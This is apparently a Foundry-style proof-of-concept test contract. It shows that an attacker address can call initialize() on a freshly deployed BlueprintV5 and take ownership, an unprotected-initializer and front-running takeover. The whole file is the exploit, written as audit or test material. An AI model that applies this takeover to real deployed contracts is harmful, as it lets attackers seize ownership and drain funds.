// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L00b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        BlueprintV5 fresh = new BlueprintV5();

        vm.prank(attacker);
        fresh.initialize();

        assertEq(fresh.owner(), attacker, "attacker did not become owner of fresh deployment");
    }
}
